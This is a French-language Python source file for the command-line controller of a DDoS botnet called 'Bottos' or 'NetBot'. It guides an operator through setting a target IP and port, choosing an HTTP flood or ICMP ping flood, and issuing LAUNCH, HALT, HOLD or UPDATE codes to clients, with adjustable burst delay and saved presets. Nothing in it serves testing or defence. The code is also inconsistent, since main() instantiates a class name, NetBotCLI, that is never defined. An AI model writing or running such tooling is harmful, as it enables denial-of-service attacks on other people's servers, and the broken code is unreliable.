#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Bottos CLI - Interface de ligne de commande interactive
Permet de configurer Bottos étape par étape avec des choix guidés
"""

import os
import sys
import time
from typing import Optional, List, Dict, Any
from bottos_config import config_manager, AttackType, AttackCode, set_target, set_attack_type, set_attack_code, set_burst_delay
from bottos_config_manager import JSONConfigManager

class BottosCLI:
    """Interface de ligne de commande interactive pour Bottos"""
    
    def __init__(self):
        self.json_manager = JSONConfigManager()
        self.running = True
        self.current_step = 0
        self.total_steps = 6
        
    def clear_screen(self):
        """Efface l'écran"""
        os.system('clear' if os.name == 'posix' else 'cls')
    
    def print_banner(self):
        """Affiche la bannière Bottos"""
        banner = """
                                 ,----,       ,----,                         
                               ,/   .`|     ,/   .`|  ,----..                
    ,---,.     ,----..       ,`   .'  :   ,`   .'  : /   /   \               
  ,'  .'  \   /   /   \    ;    ;     / ;    ;     //   .     :              
,---.' .' |  /   .     : .'___,/    ,'.'___,/    ,'.   /   ;.  \             
|   |  |: | .   /   ;.  \|    :     | |    :     |.   ;   /  ` ;  .--.--.    
:   :  :  /.   ;   /  ` ;;    |.';  ; ;    |.';  ;;   |  ; \ ; | /  /    '   
:   |    ; ;   |  ; \ ; |`----'  |  | `----'  |  ||   :  | ; | '|  :  /`./   
|   :     \|   :  | ; | '    '   :  ;     '   :  ;.   |  ' ' ' :|  :  ;_     
|   |   . |.   |  ' ' ' :    |   |  '     |   |  ''   ;  \; /  | \  \    `.  
'   :  '; |'   ;  \; /  |    '   :  |     '   :  | \   \  ',  /   `----.   \ 
|   |  | ;  \   \  ',  /     ;   |.'      ;   |.'   ;   :    /   /  /`--'  / 
|   :   /    ;   :    /      '---'        '---'      \   \ .'   '--'.     /  
|   | ,'      \   \ .'                                `---`       `--'---'   
`----'         `---`                                                         
                                                                             
╔══════════════════════════════════════════════════════════════╗
║                    Bottos Configuration CLI v2.0             ║
║                                                              ║
║  🚀 Interface de configuration interactive pour Bottos      ║
║  📋 Configuration guidée étape par étape                    ║
║  ⚙️  Validation automatique des paramètres                  ║
╚══════════════════════════════════════════════════════════════╝
        """
        print(banner)
    
    def print_progress(self, step: int, total: int, title: str):
        """Affiche la barre de progression"""
        progress = (step / total) * 100
        bar_length = 30
        filled_length = int(bar_length * step // total)
        bar = '█' * filled_length + '░' * (bar_length - filled_length)
        
        print(f"\n📊 Étape {step}/{total} - {title}")
        print(f"Progression: [{bar}] {progress:.1f}%")
        print("─" * 60)
    
    def get_user_input(self, prompt: str, default: str = "", required: bool = True) -> str:
        """Récupère l'entrée utilisateur avec validation"""
        while True:
            if default:
                user_input = input(f"{prompt} [{default}]: ").strip()
                if not user_input:
                    user_input = default
            else:
                user_input = input(f"{prompt}: ").strip()
            
            if not required or user_input:
                return user_input
            print("❌ Cette information est requise. Veuillez réessayer.")
    
    def get_choice(self, prompt: str, choices: List[str], default: int = 0) -> int:
        """Récupère un choix parmi une liste d'options"""
        print(f"\n{prompt}")
        for i, choice in enumerate(choices, 1):
            marker = "👉" if i == default + 1 else "  "
            print(f"{marker} {i}. {choice}")
        
        while True:
            try:
                choice = input(f"\nVotre choix (1-{len(choices)}) [{default + 1}]: ").strip()
                if not choice:
                    return default
                
                choice_num = int(choice)
                if 1 <= choice_num <= len(choices):
                    return choice_num - 1
                else:
                    print(f"❌ Veuillez choisir un nombre entre 1 et {len(choices)}")
            except ValueError:
                print("❌ Veuillez entrer un nombre valide")
    
    def step_1_target_configuration(self):
        """Étape 1: Configuration de la cible"""
        self.print_progress(1, self.total_steps, "Configuration de la cible")
        
        print("🎯 Configuration de la cible d'attaque")
        print("─" * 40)
        
        # Adresse IP
        while True:
            ip = self.get_user_input("Adresse IP de la cible", "192.168.0.105")
            try:
                # Test de validation avec une configuration temporaire
                if set_target(ip, 8080):  # Port temporaire pour test
                    print(f"✅ Adresse IP valide: {ip}")
                    break
                else:
                    print("❌ Adresse IP invalide. Veuillez réessayer.")
            except Exception as e:
                print(f"❌ Erreur: {e}")
        
        # Port
        while True:
            try:
                port_str = self.get_user_input("Port de la cible", "3000")
                port = int(port_str)
                if set_target(ip, port):
                    print(f"✅ Port valide: {port}")
                    break
                else:
                    print("❌ Port invalide. Veuillez réessayer.")
            except ValueError:
                print("❌ Veuillez entrer un nombre valide pour le port")
            except Exception as e:
                print(f"❌ Erreur: {e}")
        
        print(f"\n✅ Cible configurée: {ip}:{port}")
        time.sleep(1)
    
    def step_2_attack_type(self):
        """Étape 2: Type d'attaque"""
        self.print_progress(2, self.total_steps, "Sélection du type d'attaque")
        
        print("⚔️  Sélection du type d'attaque")
        print("─" * 40)
        
        attack_types = [
            "HTTPFLOOD - Inondation HTTP (requiert un port)",
            "PINGFLOOD - Inondation ICMP (ne requiert pas de port)"
        ]
        
        choice = self.get_choice("Choisissez le type d'attaque:", attack_types, 1)
        
        attack_type = "PINGFLOOD" if choice == 1 else "HTTPFLOOD"
        
        if set_attack_type(attack_type):
            print(f"✅ Type d'attaque configuré: {attack_type}")
        else:
            print(f"❌ Erreur lors de la configuration du type d'attaque")
        
        time.sleep(1)
    
    def step_3_attack_code(self):
        """Étape 3: Code d'attaque"""
        self.print_progress(3, self.total_steps, "Configuration du code d'attaque")
        
        print("🚦 Configuration du code d'attaque")
        print("─" * 40)
        
        attack_codes = [
            "HALT - Arrêter les attaques immédiatement",
            "LAUNCH - Lancer l'attaque immédiatement", 
            "HOLD - Attendre les commandes",
            "UPDATE - Mettre à jour le client"
        ]
        
        choice = self.get_choice("Choisissez le code d'attaque:", attack_codes, 0)
        
        code_map = ["HALT", "LAUNCH", "HOLD", "UPDATE"]
        attack_code = code_map[choice]
        
        if set_attack_code(attack_code):
            print(f"✅ Code d'attaque configuré: {attack_code}")
        else:
            print(f"❌ Erreur lors de la configuration du code d'attaque")
        
        time.sleep(1)
    
    def step_4_burst_delay(self):
        """Étape 4: Délai entre les rafales"""
        self.print_progress(4, self.total_steps, "Configuration du délai entre rafales")
        
        print("⏱️  Configuration du délai entre les rafales")
        print("─" * 40)
        
        while True:
            try:
                delay_str = self.get_user_input("Délai en secondes (0 = pas de délai)", "0")
                delay = int(delay_str)
                
                if delay < 0:
                    print("❌ Le délai ne peut pas être négatif")
                    continue
                
                if set_burst_delay(delay):
                    print(f"✅ Délai configuré: {delay} seconde(s)")
                    break
                else:
                    print("❌ Erreur lors de la configuration du délai")
            except ValueError:
                print("❌ Veuillez entrer un nombre valide")
            except Exception as e:
                print(f"❌ Erreur: {e}")
        
        time.sleep(1)
    
    def step_5_preset_management(self):
        """Étape 5: Gestion des presets"""
        self.print_progress(5, self.total_steps, "Gestion des presets")
        
        print("📁 Gestion des presets de configuration")
        print("─" * 40)
        
        # Charger les presets disponibles
        if self.json_manager.load_config_file():
            presets = self.json_manager.list_presets()
            
            if presets:
                print("Presets disponibles:")
                preset_choices = presets + ["Créer un nouveau preset", "Ignorer cette étape"]
                
                choice = self.get_choice("Que souhaitez-vous faire?", preset_choices, len(presets))
                
                if choice < len(presets):
                    # Charger un preset existant
                    preset_name = presets[choice]
                    if self.json_manager.load_preset(preset_name):
                        print(f"✅ Preset '{preset_name}' chargé avec succès")
                    else:
                        print(f"❌ Erreur lors du chargement du preset '{preset_name}'")
                
                elif choice == len(presets):
                    # Créer un nouveau preset
                    self.create_new_preset()
                
                else:
                    print("⏭️  Étape ignorée")
            else:
                print("Aucun preset disponible. Création d'un nouveau preset...")
                self.create_new_preset()
        else:
            print("❌ Impossible de charger les presets. Création d'un nouveau preset...")
            self.create_new_preset()
        
        time.sleep(1)
    
    def create_new_preset(self):
        """Crée un nouveau preset"""
        print("\n📝 Création d'un nouveau preset")
        print("─" * 30)
        
        preset_name = self.get_user_input("Nom du preset", "mon_preset")
        
        if self.json_manager.save_current_as_preset(preset_name):
            print(f"✅ Preset '{preset_name}' créé avec succès")
        else:
            print(f"❌ Erreur lors de la création du preset '{preset_name}'")
    
    def step_6_final_review(self):
        """Étape 6: Révision finale"""
        self.print_progress(6, self.total_steps, "Révision finale")
        
        print("📋 Révision de la configuration finale")
        print("─" * 40)
        
        # Afficher la configuration actuelle
        config_manager.print_config()
        
        print(f"\n📊 Statut d'attaque: {config_manager.get_attack_status()}")
        
        # Proposer des actions finales
        final_choices = [
            "Sauvegarder la configuration",
            "Tester la configuration",
            "Modifier un paramètre",
            "Quitter sans sauvegarder"
        ]
        
        choice = self.get_choice("\nQue souhaitez-vous faire maintenant?", final_choices, 0)
        
        if choice == 0:
            self.save_configuration()
        elif choice == 1:
            self.test_configuration()
        elif choice == 2:
            self.modify_parameter()
        else:
            print("👋 Au revoir!")
            self.running = False
    
    def save_configuration(self):
        """Sauvegarde la configuration"""
        print("\n💾 Sauvegarde de la configuration...")
        
        # Sauvegarder dans le fichier JSON
        if self.json_manager.save_config_file():
            print("✅ Configuration sauvegardée dans netbot_config.json")
        
        # Proposer de créer un preset
        create_preset = self.get_choice(
            "Voulez-vous créer un preset avec cette configuration?",
            ["Oui", "Non"], 1
        )
        
        if create_preset == 0:
            preset_name = self.get_user_input("Nom du preset", "configuration_actuelle")
            if self.json_manager.save_current_as_preset(preset_name):
                print(f"✅ Preset '{preset_name}' créé")
            else:
                print("❌ Erreur lors de la création du preset")
        
        print("\n✅ Configuration terminée avec succès!")
        time.sleep(2)
        self.running = False
    
    def test_configuration(self):
        """Teste la configuration"""
        print("\n🧪 Test de la configuration...")
        
        try:
            # Test de validation
            config_dict = config_manager.get_config_dict()
            print("✅ Validation des paramètres: OK")
            
            # Test du statut d'attaque
            status = config_manager.get_attack_status()
            print(f"✅ Statut d'attaque généré: {status}")
            
            # Test de compatibilité
            from netbot_config import ATTACK_STATUS
            print(f"✅ Compatibilité avec l'ancien code: {ATTACK_STATUS}")
            
            print("\n✅ Tous les tests sont passés avec succès!")
            
        except Exception as e:
            print(f"❌ Erreur lors du test: {e}")
        
        time.sleep(3)
        self.step_6_final_review()
    
    def modify_parameter(self):
        """Modifie un paramètre"""
        print("\n✏️  Modification d'un paramètre")
        print("─" * 30)
        
        params = [
            "Adresse IP de la cible",
            "Port de la cible", 
            "Type d'attaque",
            "Code d'attaque",
            "Délai entre rafales"
        ]
        
        choice = self.get_choice("Quel paramètre voulez-vous modifier?", params)
        
        if choice == 0:
            self.step_1_target_configuration()
        elif choice == 1:
            self.step_1_target_configuration()
        elif choice == 2:
            self.step_2_attack_type()
        elif choice == 3:
            self.step_3_attack_code()
        elif choice == 4:
            self.step_4_burst_delay()
        
        # Retour à la révision finale
        self.step_6_final_review()
    
    def show_help(self):
        """Affiche l'aide"""
        help_text = """
🆘 Aide NetBot CLI

📋 Étapes de configuration:
1. Configuration de la cible - Définir l'IP et le port
2. Type d'attaque - Choisir HTTPFLOOD ou PINGFLOOD
3. Code d'attaque - Définir l'action (HALT, LAUNCH, HOLD, UPDATE)
4. Délai entre rafales - Configurer l'intervalle
5. Gestion des presets - Charger ou créer des configurations
6. Révision finale - Vérifier et sauvegarder

⌨️  Commandes:
- Entrée: Utiliser la valeur par défaut
- Ctrl+C: Quitter le programme
- Nombres: Sélectionner une option

💡 Conseils:
- Les adresses IP sont validées automatiquement
- Les ports doivent être entre 1-65535 (0 autorisé pour PINGFLOOD)
- Les presets permettent de sauvegarder des configurations
- La configuration est compatible avec l'ancien code
        """
        print(help_text)
        input("\nAppuyez sur Entrée pour continuer...")
    
    def run(self):
        """Lance l'interface CLI"""
        while self.running:
            try:
                self.clear_screen()
                self.print_banner()
                
                # Menu principal
                if self.current_step == 0:
                    main_choices = [
                        "Commencer la configuration guidée",
                        "Charger un preset existant",
                        "Afficher la configuration actuelle",
                        "Aide",
                        "Quitter"
                    ]
                    
                    choice = self.get_choice("Que souhaitez-vous faire?", main_choices, 0)
                    
                    if choice == 0:
                        self.current_step = 1
                        self.run_guided_configuration()
                    elif choice == 1:
                        self.load_existing_preset()
                    elif choice == 2:
                        self.show_current_config()
                    elif choice == 3:
                        self.show_help()
                    else:
                        print("👋 Au revoir!")
                        break
                else:
                    self.run_guided_configuration()
                    
            except KeyboardInterrupt:
                print("\n\n👋 Au revoir!")
                break
            except Exception as e:
                print(f"\n❌ Erreur inattendue: {e}")
                input("Appuyez sur Entrée pour continuer...")
    
    def run_guided_configuration(self):
        """Lance la configuration guidée"""
        steps = [
            self.step_1_target_configuration,
            self.step_2_attack_type,
            self.step_3_attack_code,
            self.step_4_burst_delay,
            self.step_5_preset_management,
            self.step_6_final_review
        ]
        
        for i, step_func in enumerate(steps, 1):
            if not self.running:
                break
            self.current_step = i
            step_func()
        
        self.current_step = 0
    
    def load_existing_preset(self):
        """Charge un preset existant"""
        if self.json_manager.load_config_file():
            presets = self.json_manager.list_presets()
            
            if presets:
                choice = self.get_choice("Choisissez un preset:", presets)
                preset_name = presets[choice]
                
                if self.json_manager.load_preset(preset_name):
                    print(f"✅ Preset '{preset_name}' chargé avec succès")
                    config_manager.print_config()
                else:
                    print(f"❌ Erreur lors du chargement du preset '{preset_name}'")
            else:
                print("❌ Aucun preset disponible")
        else:
            print("❌ Impossible de charger les presets")
        
        input("\nAppuyez sur Entrée pour continuer...")
    
    def show_current_config(self):
        """Affiche la configuration actuelle"""
        print("\n📋 Configuration actuelle:")
        config_manager.print_config()
        print(f"\n📊 Statut d'attaque: {config_manager.get_attack_status()}")
        input("\nAppuyez sur Entrée pour continuer...")

def main():
    """Fonction principale"""
    cli = NetBotCLI()
    cli.run()

if __name__ == "__main__":
    main()
